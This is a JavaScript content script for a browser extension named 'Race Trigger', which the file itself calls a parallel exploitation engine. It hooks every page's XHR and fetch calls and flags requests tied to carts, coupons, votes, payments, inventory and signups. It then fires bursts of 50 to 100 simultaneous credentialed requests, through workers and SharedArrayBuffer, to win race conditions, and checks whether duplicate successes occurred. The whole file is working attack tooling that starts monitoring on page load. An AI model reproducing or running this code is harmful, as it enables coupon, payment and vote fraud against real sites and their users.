// ============================================================
// Race Trigger v2.0 - Content Script
// Injects monitoring hooks + parallel execution engine
// ============================================================

(() => {
  'use strict';
  
  // Prevent double injection
  if (window.__RACE_TRIGGER_INJECTED__) return;
  window.__RACE_TRIGGER_INJECTED__ = true;
  
  const STATE = {
    monitoring: false,
    candidates: new Map(),
    workers: [],
    sabEnabled: false,
    crossOriginIsolated: self.crossOriginIsolated || false
  };
  
  // --- Intercept XHR ---
  const XHR_OPEN = XMLHttpRequest.prototype.open;
  const XHR_SEND = XMLHttpRequest.prototype.send;
  const FETCH_ORIG = window.fetch;
  
  // Monitor all XHR
  XMLHttpRequest.prototype.open = function(method, url) {
    this._raceTrigger = { method, url: url.toString(), timestamp: Date.now() };
    return XHR_OPEN.apply(this, arguments);
  };
  
  XMLHttpRequest.prototype.send = function(body) {
    const info = this._raceTrigger;
    if (info && STATE.monitoring) {
      const match = isRaceable(info.url, info.method);
      if (match) {
        const key = `${info.method}:${info.url}`;
        if (!STATE.candidates.has(key)) {
          STATE.candidates.set(key, {
            url: info.url,
            method: info.method,
            type: match.type,
            body: body,
            firstSeen: Date.now()
          });
          notifyBackground('race_candidate_detected', STATE.candidates.get(key));
        }
      }
    }
    return XHR_SEND.apply(this, arguments);
  };
  
  // Monitor fetch
  window.fetch = function(input, init = {}) {
    const url = typeof input === 'string' ? input : input.url;
    const method = (init.method || 'GET').toUpperCase();
    
    if (STATE.monitoring && method !== 'GET') {
      const match = isRaceable(url, method);
      if (match) {
        const key = `${method}:${url}`;
        if (!STATE.candidates.has(key)) {
          STATE.candidates.set(key, {
            url: url,
            method: method,
            type: match.type,
            body: init.body,
            firstSeen: Date.now()
          });
          notifyBackground('race_candidate_detected', STATE.candidates.get(key));
        }
      }
    }
    
    return FETCH_ORIG.apply(this, arguments);
  };
  
  // Race signatures (mirrors background)
  const RACE_SIGS = [
    { pattern: /cart|checkout|add.?to.?cart|remove.?from.?cart/i, type: 'cart' },
    { pattern: /coupon|discount|promo|voucher|redeem|apply.?code/i, type: 'coupon' },
    { pattern: /vote|rating|review|like|dislike|upvote|downvote/i, type: 'vote' },
    { pattern: /transfer|withdraw|deposit|balance|credit|debit|payment|tip/i, type: 'financial' },
    { pattern: /inventory|stock|reserve|allocate|claim|grab|purchase|buy/i, type: 'inventory' },
    { pattern: /register|signup|create.?account|verify/i, type: 'auth' }
  ];
  
  function isRaceable(url, method) {
    if (method === 'GET') return null;
    for (const sig of RACE_SIGS) {
      if (sig.pattern.test(url) && method !== 'GET') return sig;
    }
    return null;
  }
  
  // ============================================================
  // PARALLEL EXPLOITATION ENGINE
  // ============================================================
  
  // Method 1: Direct parallel fetch (no SharedArrayBuffer needed)
  async function executeRaceBurst(endpoint, method, headers, body, concurrency, delay) {
    const results = [];
    const promises = [];
    
    const fetchOpts = {
      method: method || 'POST',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        ...(headers || {})
      },
      credentials: 'include',
      mode: 'cors',
      cache: 'no-store'
    };
    
    if (body) {
      fetchOpts.body = body;
    }
    
    // Fire ALL requests in true parallel
    for (let i = 0; i < concurrency; i++) {
      const p = (async () => {
        const t0 = performance.now();
        try {
          const resp = await fetch(endpoint.url || endpoint, {
            ...fetchOpts,
            headers: {
              ...fetchOpts.headers,
              'X-Race-Burst': `${i}`,
              'X-Race-Timestamp': `${Date.now()}`
            }
          });
          const t1 = performance.now();
          const text = await resp.text();
          return {
            index: i,
            status: resp.status,
            statusText: resp.statusText,
            body: text.substring(0, 5000),
            headers: Object.fromEntries(resp.headers.entries()),
            timestamp: t0,
            duration: t1 - t0
          };
        } catch (err) {
          return {
            index: i,
            status: 0,
            error: err.message,
            timestamp: t0,
            duration: performance.now() - t0
          };
        }
      })();
      promises.push(p);
      
      if (delay > 0 && i < concurrency - 1) {
        await new Promise(r => setTimeout(r, delay));
      }
    }
    
    const responses = await Promise.all(promises);
    return {
      results: responses,
      concurrency: concurrency,
      delay: delay,
      totalTime: responses.length ? Math.max(...responses.map(r => r.timestamp + r.duration)) - Math.min(...responses.map(r => r.timestamp)) : 0
    };
  }
  
  // Method 2: Web Worker + SharedArrayBuffer based (true atomic parallelism)
  async function executeRaceAdvanced(endpoint, method, headers, body, concurrency) {
    const results = [];
    
    // Check if SAB is available
    const sabAvailable = typeof SharedArrayBuffer !== 'undefined' && self.crossOriginIsolated;
    
    let workerCount = Math.min(concurrency, navigator.hardwareConcurrency * 4 || 16);
    let requestsPerWorker = Math.ceil(concurrency / workerCount);
    
    if (!sabAvailable) {
      // Fall back to direct fetch method
      console.warn('[RaceTrigger] SharedArrayBuffer not available, using fallback');
      return await executeRaceBurst(endpoint, method, headers, body, concurrency, 0);
    }
    
    // Create shared buffer for atomic coordination
    const sab = new SharedArrayBuffer(4 + concurrency * 8); // counter + timestamps
    const view = new Int32Array(sab);
    const floatView = new Float64Array(sab);
    
    // Spawn workers
    const workerPromises = [];
    const workerBlob = createWorkerBlob();
    const workerUrl = URL.createObjectURL(workerBlob);
    
    for (let w = 0; w < workerCount; w++) {
      const startIdx = w * requestsPerWorker;
      const endIdx = Math.min(startIdx + requestsPerWorker, concurrency);
      
      const workerOptions = { name: `race-worker-${w}` };
      if (typeof Worker !== 'undefined' && 'credentials' in Worker.prototype) {
        workerOptions.credentials = 'include';
      }
      
      const worker = new Worker(workerUrl, workerOptions);
      
      STATE.workers.push(worker);
      
      const p = new Promise((resolve) => {
        worker.onmessage = (e) => {
          if (e.data.type === 'results') {
            results.push(...e.data.results);
            resolve();
          }
        };
      });
      
      worker.postMessage({
        type: 'start',
        id: w,
        endpoint: endpoint.url || endpoint,
        method: method,
        headers: headers,
        body: body,
        startIndex: startIdx,
        count: endIdx - startIdx,
        sab: sab,
        sharedBuffer: sab
      });
      
      workerPromises.push(p);
    }
    
    // Wait for all workers
    await Promise.all(workerPromises);
    
    // Cleanup
    URL.revokeObjectURL(workerUrl);
    STATE.workers.forEach(w => w.terminate());
    STATE.workers = [];
    
    // Detect race window from shared buffer
    const raceWindowMs = analyzeRaceWindowFromTimestamps(results);
    
    // Detect if race was successful
    const raceDetected = detectRaceSuccess(results);
    
    return {
      results: results,
      stats: {
        workerCount,
        sabAvailable,
        requestsPerWorker,
        totalWorkers: workerCount
      },
      raceWindowMs,
      raceDetected
    };
  }
  
  function createWorkerBlob() {
    const code = `
      self.onmessage = function(e) {
        const { type, id, endpoint, method, headers, body, startIndex, count } = e.data;
        
        if (type === 'start') {
          const results = [];
          const promises = [];
          
          const fetchOpts = {
            method: method || 'POST',
            headers: Object.assign({
              'Content-Type': 'application/x-www-form-urlencoded',
              'X-Race-Worker': id.toString()
            }, headers || {}),
            credentials: 'include',
            mode: 'cors',
            cache: 'no-store'
          };
          
          if (body) fetchOpts.body = body;
          
          for (let i = 0; i < count; i++) {
            const idx = startIndex + i;
            const t0 = performance.now();
            
            promises.push(
              fetch(endpoint, {
                ...fetchOpts,
                headers: {
                  ...fetchOpts.headers,
                  'X-Race-Burst-Id': idx.toString()
                }
              })
              .then(async resp => {
                const t1 = performance.now();
                const text = await resp.text();
                return {
                  index: idx,
                  workerId: id,
                  status: resp.status,
                  body: text.substring(0, 5000),
                  timestamp: t0,
                  duration: t1 - t0
                };
              })
              .catch(err => ({
                index: idx, workerId: id, status: 0,
                error: err.message, timestamp: t0,
                duration: performance.now() - t0
              }))
            );
          }
          
          Promise.all(promises).then(results => {
            self.postMessage({ type: 'results', results });
          });
        }
      };
    `;
    return new Blob([code], { type: 'application/javascript' });
  }
  
  function analyzeRaceWindowFromTimestamps(results) {
    if (!results || results.length < 2) return null;
    const times = results.filter(r => r.timestamp).map(r => r.timestamp);
    return Math.max(...times) - Math.min(...times);
  }
  
  function detectRaceSuccess(results) {
    if (!results || results.length === 0) return false;
    
    const successes = results.filter(r => r.status >= 200 && r.status < 300);
    const statusCounts = {};
    results.forEach(r => {
      statusCounts[r.status] = (statusCounts[r.status] || 0) + 1;
    });
    
    // Multiple successes = race likely succeeded
    if (successes.length > 1) {
      // Check if we got same success multiple times
      const bodies = new Set(successes.map(r => simpleHash(r.body)));
      return bodies.size < successes.length;
    }
    
    return false;
  }
  
  function simpleHash(str) {
    if (!str) return 'empty';
    let hash = 0;
    for (let i = 0; i < str.length; i++) {
      hash = ((hash << 5) - hash) + str.charCodeAt(i);
      hash = hash & hash;
    }
    return 'h' + Math.abs(hash).toString(36);
  }
  
  function notifyBackground(action, data) {
    chrome.runtime.sendMessage({
      action: action,
      data: data,
      tabId: chrome.devtools?.inspectedWindow?.tabId
    }).catch(() => {});
  }
  
  // ============================================================
  // COMMAND LISTENER
  // ============================================================
  
  chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
    switch (msg.action) {
      case 'monitoring_started':
        STATE.monitoring = true;
        sendResponse({ status: 'monitoring_active', candidates: Array.from(STATE.candidates.keys()) });
        break;
        
      case 'monitoring_stopped':
        STATE.monitoring = false;
        sendResponse({ status: 'monitoring_stopped' });
        break;
        
      case 'execute_race_burst':
        executeRaceBurst(
          msg.endpoint,
          msg.method,
          msg.headers,
          msg.body,
          msg.concurrency || 50,
          msg.delay || 0
        ).then(result => sendResponse(result));
        return true;
        
      case 'execute_race_advanced':
        executeRaceAdvanced(
          msg.endpoint,
          msg.method,
          msg.headers,
          msg.body,
          msg.concurrency || 100
        ).then(result => sendResponse(result));
        return true;
        
      case 'get_candidates':
        sendResponse({
          candidates: Array.from(STATE.candidates.values()),
          monitoring: STATE.monitoring
        });
        break;
        
      case 'get_sab_status':
        sendResponse({
          sabAvailable: typeof SharedArrayBuffer !== 'undefined',
          crossOriginIsolated: self.crossOriginIsolated || false
        });
        break;
    }
  });
  
  // Auto-start monitoring on most pages
  STATE.monitoring = true;
  
  console.log('[RaceTrigger] Engine loaded. Monitoring', 
    STATE.crossOriginIsolated ? 'with SharedArrayBuffer' : 'with fallback mode');
})();